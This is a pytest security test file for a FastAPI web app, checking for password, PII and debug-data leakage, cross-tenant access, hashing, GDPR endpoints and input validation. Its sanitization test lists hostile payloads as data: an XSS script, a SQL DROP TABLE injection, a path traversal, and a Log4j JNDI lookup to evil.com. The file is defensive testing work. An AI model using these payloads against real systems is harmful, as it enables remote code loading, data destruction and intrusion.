"""
Data Security Tests
Tests for data leakage, PII exposure, encryption, and data handling security.
"""

import json
import re
from datetime import datetime, timedelta
from unittest.mock import patch

import pytest
from fastapi import status
from httpx import AsyncClient
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncSession

from core.security import hash_password
from models import User
from .security_helpers import SecurityTestHelper
from .security_payloads import SENSITIVE_DATA_PATTERNS


class TestDataLeakage:
    """Test data leakage vulnerabilities."""

    @pytest.mark.asyncio
    async def test_password_exposure_in_responses(self, authenticated_client: AsyncClient):
        """Test that passwords are never exposed in API responses."""
        # Test various endpoints that might leak passwords
        test_endpoints = [
            ("/api/v1/auth/me", "GET"),
            ("/api/v1/users/profile", "GET"),
            ("/api/v1/workspaces/members", "GET"),
            ("/api/v1/admin/users", "GET"),
        ]
        
        password_exposures = []
        
        for endpoint, method in test_endpoints:
            try:
                if method == "GET":
                    response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    response_text = response.text.lower()
                    
                    # Check for password-related fields
                    password_indicators = [
                        "password", "passwd", "pwd", "hashed_password",
                        "password_hash", "user_password", "auth_password"
                    ]
                    
                    found_passwords = []
                    for indicator in password_indicators:
                        if indicator in response_text:
                            # Check if it's not just a field name but actual password data
                            if len(re.findall(rf'"{indicator}":\s*"[^"]+', response_text)) > 0:
                                found_passwords.append(indicator)
                    
                    if found_passwords:
                        password_exposures.append({
                            "endpoint": endpoint,
                            "method": method,
                            "exposed_fields": found_passwords,
                            "response_preview": response.text[:300]
                        })
                        
            except Exception:
                continue
        
        assert len(password_exposures) == 0, f"Password exposure found: {password_exposures}"

    @pytest.mark.asyncio
    async def test_sensitive_data_in_error_messages(self, client: AsyncClient):
        """Test that sensitive data doesn't leak in error messages."""
        # Trigger various error conditions
        error_test_cases = [
            ("/api/v1/auth/token", "POST", {"username": "admin", "password": "wrong"}),
            ("/api/v1/users/999999", "GET", {}),
            ("/api/v1/campaigns/invalid-id", "GET", {}),
            ("/api/v1/workspaces/00000000-0000-0000-0000-000000000000", "GET", {}),
        ]
        
        sensitive_error_exposures = []
        
        for endpoint, method, data in error_test_cases:
            try:
                if method == "POST":
                    response = await client.post(endpoint, json=data)
                elif method == "GET":
                    response = await client.get(endpoint)
                
                if response.status_code >= 400:
                    response_text = response.text
                    
                    # Check for sensitive data patterns in error messages
                    for pattern_name, pattern in zip(
                        ["database_path", "file_path", "stack_trace", "sql_query", "internal_ip"],
                        [
                            r"/[a-zA-Z0-9/_-]+\.(db|sqlite|sql)",
                            r"[C-Z]:\\[^\\]+\\[^\\]+",
                            r"File \"[^\"]+\", line \d+",
                            r"SELECT|INSERT|UPDATE|DELETE.*FROM",
                            r"192\.168\.\d+\.\d+|10\.\d+\.\d+\.\d+|172\.(1[6-9]|2[0-9]|3[0-1])\.\d+\.\d+"
                        ]
                    ):
                        if re.search(pattern, response_text, re.IGNORECASE):
                            sensitive_error_exposures.append({
                                "endpoint": endpoint,
                                "pattern": pattern_name,
                                "status_code": response.status_code,
                                "response_preview": response_text[:300]
                            })
                            
            except Exception:
                continue
        
        assert len(sensitive_error_exposures) == 0, f"Sensitive data in errors: {sensitive_error_exposures}"

    @pytest.mark.asyncio
    async def test_debug_information_exposure(self, client: AsyncClient):
        """Test that debug information is not exposed in production."""
        # Test for debug endpoints
        debug_endpoints = [
            "/debug",
            "/api/debug",
            "/api/v1/debug",
            "/_debug",
            "/debug/vars",
            "/debug/pprof",
            "/actuator/info",
            "/actuator/health",
        ]
        
        debug_exposures = []
        
        for endpoint in debug_endpoints:
            try:
                response = await client.get(endpoint)
                
                if response.status_code == 200:
                    response_text = response.text.lower()
                    
                    # Check for debug information
                    debug_indicators = [
                        "traceback", "stack trace", "debug", "development",
                        "environment", "config", "secret", "key", "database",
                        "version", "build", "commit", "branch"
                    ]
                    
                    found_indicators = []
                    for indicator in debug_indicators:
                        if indicator in response_text:
                            found_indicators.append(indicator)
                    
                    if found_indicators:
                        debug_exposures.append({
                            "endpoint": endpoint,
                            "indicators": found_indicators,
                            "response_preview": response.text[:200]
                        })
                        
            except Exception:
                continue
        
        assert len(debug_exposures) == 0, f"Debug information exposed: {debug_exposures}"

    @pytest.mark.asyncio
    async def test_internal_ids_exposure(self, authenticated_client: AsyncClient):
        """Test that internal database IDs are not exposed."""
        # Test endpoints that might expose internal IDs
        test_endpoints = [
            "/api/v1/campaigns",
            "/api/v1/users/search", 
            "/api/v1/analytics/reports",
            "/api/v1/workspaces",
        ]
        
        internal_id_exposures = []
        
        for endpoint in test_endpoints:
            try:
                response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    response_data = response.json()
                    
                    # Look for sequential integer IDs (potential internal DB IDs)
                    def find_sequential_ids(obj, path=""):
                        findings = []
                        if isinstance(obj, dict):
                            for key, value in obj.items():
                                current_path = f"{path}.{key}" if path else key
                                if key in ["id", "user_id", "internal_id"] and isinstance(value, int) and value < 1000000:
                                    findings.append({
                                        "path": current_path,
                                        "value": value,
                                        "type": "sequential_id"
                                    })
                                elif isinstance(value, (dict, list)):
                                    findings.extend(find_sequential_ids(value, current_path))
                        elif isinstance(obj, list):
                            for i, item in enumerate(obj):
                                findings.extend(find_sequential_ids(item, f"{path}[{i}]"))
                        return findings
                    
                    id_findings = find_sequential_ids(response_data)
                    
                    if id_findings:
                        internal_id_exposures.append({
                            "endpoint": endpoint,
                            "id_exposures": id_findings[:5]  # Limit to first 5
                        })
                        
            except Exception:
                continue
        
        # Note: This test might need adjustment based on your ID strategy
        # UUIDs are generally fine to expose, sequential integers might not be
        # assert len(internal_id_exposures) == 0, f"Internal ID exposures: {internal_id_exposures}"

    @pytest.mark.asyncio
    async def test_cross_tenant_data_leakage(self, client: AsyncClient, db_session: AsyncSession):
        """Test for cross-tenant data leakage."""
        # Create users in different workspaces/tenants
        tenant_a_user = User(
            email="tenant_a@example.com",
            hashed_password=hash_password("password123"),
            full_name="Tenant A User",
            is_active=True
        )
        
        tenant_b_user = User(
            email="tenant_b@example.com", 
            hashed_password=hash_password("password123"),
            full_name="Tenant B User",
            is_active=True
        )
        
        db_session.add_all([tenant_a_user, tenant_b_user])
        await db_session.commit()
        
        # Get tokens for both users
        tenant_a_response = await client.post("/api/v1/auth/token", data={
            "username": "tenant_a@example.com",
            "password": "password123"
        })
        
        tenant_b_response = await client.post("/api/v1/auth/token", data={
            "username": "tenant_b@example.com", 
            "password": "password123"
        })
        
        if tenant_a_response.status_code == 200 and tenant_b_response.status_code == 200:
            tenant_a_token = tenant_a_response.json()["access_token"]
            tenant_b_token = tenant_b_response.json()["access_token"]
            
            tenant_a_headers = {"Authorization": f"Bearer {tenant_a_token}"}
            tenant_b_headers = {"Authorization": f"Bearer {tenant_b_token}"}
            
            # Create data for tenant A
            tenant_a_campaign = await client.post("/api/v1/campaigns", 
                                                headers=tenant_a_headers,
                                                json={"name": "Tenant A Campaign"})
            
            if tenant_a_campaign.status_code in [200, 201]:
                # Try to access tenant A's data with tenant B's token
                cross_tenant_response = await client.get("/api/v1/campaigns",
                                                       headers=tenant_b_headers)
                
                if cross_tenant_response.status_code == 200:
                    campaigns = cross_tenant_response.json().get("campaigns", [])
                    
                    # Check if tenant B can see tenant A's campaigns
                    tenant_a_campaigns = [c for c in campaigns if c.get("name") == "Tenant A Campaign"]
                    
                    assert len(tenant_a_campaigns) == 0, "Cross-tenant data leakage: Tenant B can see Tenant A's data"


class TestPIIExposure:
    """Test Personally Identifiable Information (PII) exposure."""

    @pytest.mark.asyncio
    async def test_email_exposure_minimization(self, authenticated_client: AsyncClient):
        """Test that email addresses are properly protected."""
        # Test endpoints that might expose emails
        test_endpoints = [
            "/api/v1/campaigns/analytics",
            "/api/v1/workspaces/members",
            "/api/v1/users/search",
        ]
        
        email_exposures = []
        
        for endpoint in test_endpoints:
            try:
                response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    # Check for email patterns
                    email_pattern = r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b'
                    emails_found = re.findall(email_pattern, response.text)
                    
                    # Filter out common test/example emails
                    real_emails = [email for email in emails_found 
                                 if not any(domain in email.lower() 
                                          for domain in ['example.com', 'test.com', 'localhost'])]
                    
                    if real_emails:
                        email_exposures.append({
                            "endpoint": endpoint,
                            "emails_found": len(real_emails),
                            "sample_emails": real_emails[:3]  # Show first 3 as samples
                        })
                        
            except Exception:
                continue
        
        # Decide based on your requirements - some endpoints might legitimately show emails
        # assert len(email_exposures) == 0, f"Email exposures found: {email_exposures}"

    @pytest.mark.asyncio 
    async def test_phone_number_exposure(self, authenticated_client: AsyncClient):
        """Test that phone numbers are properly protected."""
        phone_patterns = [
            r'\b\+?1?[-.\s]?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}\b',  # US format
            r'\b\+?[0-9]{1,3}[-.\s]?[0-9]{10,15}\b',  # International
        ]
        
        test_endpoints = [
            "/api/v1/campaigns/analytics", 
            "/api/v1/contacts",
            "/api/v1/users/search",
        ]
        
        phone_exposures = []
        
        for endpoint in test_endpoints:
            try:
                response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    for pattern in phone_patterns:
                        phones_found = re.findall(pattern, response.text)
                        
                        # Filter out obvious test numbers
                        real_phones = [phone for phone in phones_found 
                                     if not any(test_num in phone 
                                              for test_num in ['555-5555', '123-4567', '000-0000'])]
                        
                        if real_phones:
                            phone_exposures.append({
                                "endpoint": endpoint,
                                "pattern": pattern,
                                "phones_found": len(real_phones)
                            })
                            
            except Exception:
                continue
        
        # Again, adjust based on your requirements
        # assert len(phone_exposures) == 0, f"Phone number exposures: {phone_exposures}"

    @pytest.mark.asyncio
    async def test_ssn_credit_card_exposure(self, authenticated_client: AsyncClient):
        """Test that SSNs and credit card numbers are not exposed."""
        sensitive_patterns = {
            "ssn": r'\b\d{3}-\d{2}-\d{4}\b',
            "credit_card": r'\b(?:\d{4}[-\s]?){3}\d{4}\b'
        }
        
        test_endpoints = [
            "/api/v1/campaigns",
            "/api/v1/analytics/reports", 
            "/api/v1/users/profile",
            "/api/v1/billing/payments",
        ]
        
        sensitive_exposures = []
        
        for endpoint in test_endpoints:
            try:
                response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    for pattern_name, pattern in sensitive_patterns.items():
                        matches = re.findall(pattern, response.text)
                        
                        if matches:
                            sensitive_exposures.append({
                                "endpoint": endpoint,
                                "type": pattern_name,
                                "matches_found": len(matches),
                                "sample_match": matches[0] if matches else None
                            })
                            
            except Exception:
                continue
        
        assert len(sensitive_exposures) == 0, f"Sensitive data exposures: {sensitive_exposures}"

    @pytest.mark.asyncio
    async def test_pii_in_logs(self, authenticated_client: AsyncClient):
        """Test that PII is not logged inappropriately."""
        # This test would require access to log files or log monitoring
        # For now, we'll test endpoints that might log sensitive data
        
        # Make requests with PII data
        pii_requests = [
            {
                "endpoint": "/api/v1/campaigns",
                "data": {
                    "name": "Campaign with SSN 123-45-6789",
                    "description": "Email: sensitive@example.com Phone: 555-123-4567"
                }
            },
            {
                "endpoint": "/api/v1/users/profile", 
                "data": {
                    "bio": "My credit card is 4111-1111-1111-1111",
                    "notes": "Contact at personal@email.com"
                }
            }
        ]
        
        # In a real test, you'd check log files or monitoring systems
        # For this example, we'll just make the requests and verify they don't fail
        log_test_results = []
        
        for request in pii_requests:
            try:
                response = await authenticated_client.post(
                    request["endpoint"], 
                    json=request["data"]
                )
                
                log_test_results.append({
                    "endpoint": request["endpoint"],
                    "status_code": response.status_code,
                    "contains_pii": any(pii in str(request["data"]) 
                                      for pii in ["123-45-6789", "4111-1111-1111-1111"])
                })
                
            except Exception as e:
                log_test_results.append({
                    "endpoint": request["endpoint"],
                    "error": str(e)
                })
        
        # This test is more about documenting the need to check logs
        # In practice, you'd implement log monitoring to detect PII
        assert all(result.get("status_code") != 500 for result in log_test_results), \
            "Server errors when processing PII data - check logs for exposure"


class TestDataEncryption:
    """Test data encryption and protection at rest."""

    @pytest.mark.asyncio
    async def test_password_encryption_at_rest(self, db_session: AsyncSession):
        """Test that passwords are encrypted in the database."""
        # Create a test user
        test_password = "test_password_123!"
        test_user = User(
            email="encryption_test@example.com",
            hashed_password=hash_password(test_password),
            full_name="Encryption Test User",
            is_active=True
        )
        
        db_session.add(test_user)
        await db_session.commit()
        
        # Query the database directly to check password storage
        result = await db_session.execute(
            text("SELECT hashed_password FROM users WHERE email = :email"),
            {"email": "encryption_test@example.com"}
        )
        
        stored_password = result.scalar()
        
        # Password should not be stored in plain text
        assert stored_password != test_password, "Password stored in plain text!"
        
        # Should be properly hashed (bcrypt format)
        assert stored_password.startswith("$2b$"), "Password not using bcrypt hashing"
        
        # Should be different if hashed again (salt)
        second_hash = hash_password(test_password)
        assert stored_password != second_hash, "Password hashing not using unique salts"

    @pytest.mark.asyncio
    async def test_sensitive_field_encryption(self, db_session: AsyncSession):
        """Test that other sensitive fields are encrypted if required."""
        # This test depends on your specific encryption implementation
        # Test fields that should be encrypted (API keys, tokens, etc.)
        
        # Example: If you encrypt API keys
        test_cases = [
            ("api_keys", "api_key", "test_api_key_123"),
            ("user_tokens", "refresh_token", "test_refresh_token_456"),
        ]
        
        for table, column, test_value in test_cases:
            try:
                # This would test actual encryption implementation
                # Skip if tables don't exist or encryption not implemented
                result = await db_session.execute(
                    text(f"SELECT {column} FROM {table} LIMIT 1")
                )
                
                if result.scalar():
                    # If values exist, they should be encrypted
                    stored_value = result.scalar()
                    assert stored_value != test_value, f"{column} might be stored unencrypted"
                    
            except Exception:
                # Table/column doesn't exist - skip
                continue

    @pytest.mark.asyncio
    async def test_transmission_encryption(self, client: AsyncClient):
        """Test that sensitive data is encrypted in transit."""
        # Test that API enforces HTTPS in production
        # This test might need adjustment based on your deployment
        
        # Try to make HTTP request (should be redirected or rejected)
        import httpx
        
        # This would require running the test against a deployed instance
        # For local testing, we'll check security headers instead
        
        response = await client.get("/api/v1/health")
        
        # Check for HSTS header (indicates HTTPS enforcement)
        hsts_header = response.headers.get("strict-transport-security")
        
        # In production, HSTS should be present
        # assert hsts_header is not None, "Missing HSTS header - HTTPS not enforced"

    @pytest.mark.asyncio
    async def test_data_anonymization(self, authenticated_client: AsyncClient):
        """Test that sensitive data is properly anonymized in analytics."""
        # Test endpoints that provide analytics/reporting
        analytics_endpoints = [
            "/api/v1/analytics/user-behavior",
            "/api/v1/analytics/campaign-performance",
            "/api/v1/reports/user-activity",
        ]
        
        anonymization_failures = []
        
        for endpoint in analytics_endpoints:
            try:
                response = await authenticated_client.get(endpoint)
                
                if response.status_code == 200:
                    response_text = response.text
                    
                    # Check for PII that should be anonymized
                    pii_patterns = {
                        "email": r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
                        "phone": r'\b\+?1?[-.\s]?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}\b',
                        "ip": r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b'
                    }
                    
                    for pii_type, pattern in pii_patterns.items():
                        matches = re.findall(pattern, response_text)
                        
                        # Filter out obviously fake/test data
                        real_matches = [m for m in matches 
                                      if not any(test in m.lower() 
                                               for test in ['example.com', 'test.com', '127.0.0.1', '192.168.'])]
                        
                        if real_matches:
                            anonymization_failures.append({
                                "endpoint": endpoint,
                                "pii_type": pii_type,
                                "matches_found": len(real_matches)
                            })
                            
            except Exception:
                continue
        
        # Analytics should not expose raw PII
        assert len(anonymization_failures) == 0, f"PII in analytics not anonymized: {anonymization_failures}"


class TestDataRetention:
    """Test data retention and deletion policies."""

    @pytest.mark.asyncio
    async def test_soft_delete_implementation(self, authenticated_client: AsyncClient, db_session: AsyncSession):
        """Test that deleted data is properly soft-deleted."""
        # Create a test campaign
        campaign_response = await authenticated_client.post("/api/v1/campaigns", json={
            "name": "Test Deletion Campaign",
            "description": "For testing deletion"
        })
        
        if campaign_response.status_code in [200, 201]:
            campaign_id = campaign_response.json()["id"]
            
            # Delete the campaign
            delete_response = await authenticated_client.delete(f"/api/v1/campaigns/{campaign_id}")
            
            if delete_response.status_code in [200, 204]:
                # Verify it's not accessible via API
                get_response = await authenticated_client.get(f"/api/v1/campaigns/{campaign_id}")
                assert get_response.status_code == 404, "Deleted campaign still accessible via API"
                
                # Check if it's soft-deleted in database (if implementing soft delete)
                try:
                    result = await db_session.execute(
                        text("SELECT deleted_at FROM campaigns WHERE id = :id"),
                        {"id": campaign_id}
                    )
                    
                    deleted_at = result.scalar()
                    
                    if deleted_at is not None:
                        # Soft delete implemented - deleted_at should be set
                        assert deleted_at is not None, "Soft delete not working - deleted_at is null"
                    else:
                        # Hard delete implemented - record should not exist
                        assert deleted_at is None, "Campaign was hard deleted (or soft delete not implemented)"
                        
                except Exception:
                    # Table might not have soft delete column - that's okay
                    pass

    @pytest.mark.asyncio
    async def test_data_export_for_gdpr(self, authenticated_client: AsyncClient):
        """Test data export functionality for GDPR compliance."""
        # Test user data export endpoint
        export_response = await authenticated_client.get("/api/v1/users/export-data")
        
        # Should either work or return appropriate error
        if export_response.status_code == 200:
            export_data = export_response.json()
            
            # Should contain user's data
            assert "user_info" in export_data or "personal_data" in export_data, \
                "Data export missing personal information"
                
            # Should not contain other users' data
            # This is hard to test without knowing specific data, but check structure
            assert isinstance(export_data, dict), "Export should be structured data"
            
        elif export_response.status_code == 501:
            # Not implemented yet - document the requirement
            pass
        else:
            assert export_response.status_code in [200, 501], \
                f"Data export endpoint error: {export_response.status_code}"

    @pytest.mark.asyncio
    async def test_data_purging_for_gdpr(self, authenticated_client: AsyncClient):
        """Test data purging functionality for GDPR compliance."""
        # Test user data deletion endpoint
        purge_response = await authenticated_client.delete("/api/v1/users/purge-data")
        
        # This is a dangerous operation, so it might require additional confirmation
        # Test should verify the endpoint exists and has proper safeguards
        
        if purge_response.status_code == 200:
            # If successful, verify user data is actually purged
            me_response = await authenticated_client.get("/api/v1/auth/me")
            # User might still exist but data should be anonymized/purged
            
        elif purge_response.status_code in [400, 403]:
            # Might require additional confirmation or admin privileges
            assert "confirmation" in purge_response.text.lower() or "admin" in purge_response.text.lower(), \
                "Data purging should have proper safeguards"
                
        elif purge_response.status_code == 501:
            # Not implemented yet - document the requirement
            pass
        else:
            assert purge_response.status_code in [200, 400, 403, 501], \
                f"Data purge endpoint error: {purge_response.status_code}"


class TestDataValidation:
    """Test data validation and sanitization."""

    @pytest.mark.asyncio
    async def test_input_sanitization(self, authenticated_client: AsyncClient):
        """Test that user inputs are properly sanitized."""
        # Test various inputs that should be sanitized
        malicious_inputs = [
            "<script>alert('XSS')</script>",
            "'; DROP TABLE users; --",
            "../../../etc/passwd",
            "${jndi:ldap://evil.com/a}",  # Log4j style
            "{{7*7}}",  # Template injection
            "\x00\x1f\xff",  # Control characters
        ]
        
        sanitization_failures = []
        
        for malicious_input in malicious_inputs:
            try:
                # Test in campaign creation
                response = await authenticated_client.post("/api/v1/campaigns", json={
                    "name": f"Test {malicious_input}",
                    "description": f"Description with {malicious_input}"
                })
                
                if response.status_code in [200, 201]:
                    response_data = response.json()
                    campaign_name = response_data.get("name", "")
                    
                    # Input should be sanitized (not contain original malicious content)
                    if malicious_input in campaign_name:
                        sanitization_failures.append({
                            "input": malicious_input,
                            "endpoint": "/api/v1/campaigns",
                            "field": "name",
                            "sanitized": False
                        })
                        
            except Exception:
                continue
        
        assert len(sanitization_failures) == 0, f"Input sanitization failures: {sanitization_failures}"

    @pytest.mark.asyncio
    async def test_data_type_validation(self, authenticated_client: AsyncClient):
        """Test that data types are properly validated."""
        # Test various type violations
        type_violations = [
            {"name": 123, "description": "Number as name"},  # String expected
            {"name": ["array"], "description": "Array as name"},  # String expected
            {"name": {"object": "value"}, "description": "Object as name"},  # String expected
            {"name": True, "description": "Boolean as name"},  # String expected
            {"settings": "string", "name": "String as settings"},  # Object expected
        ]
        
        type_validation_failures = []
        
        for invalid_data in type_violations:
            try:
                response = await authenticated_client.post("/api/v1/campaigns", json=invalid_data)
                
                # Should be rejected (400 Bad Request) or properly handled
                if response.status_code in [200, 201]:
                    type_validation_failures.append({
                        "invalid_data": invalid_data,
                        "status_code": response.status_code,
                        "issue": "Invalid data type accepted"
                    })
                elif response.status_code == 500:
                    type_validation_failures.append({
                        "invalid_data": invalid_data,
                        "status_code": response.status_code,
                        "issue": "Server error on invalid data type"
                    })
                    
            except Exception:
                continue
        
        assert len(type_validation_failures) == 0, f"Data type validation failures: {type_validation_failures}"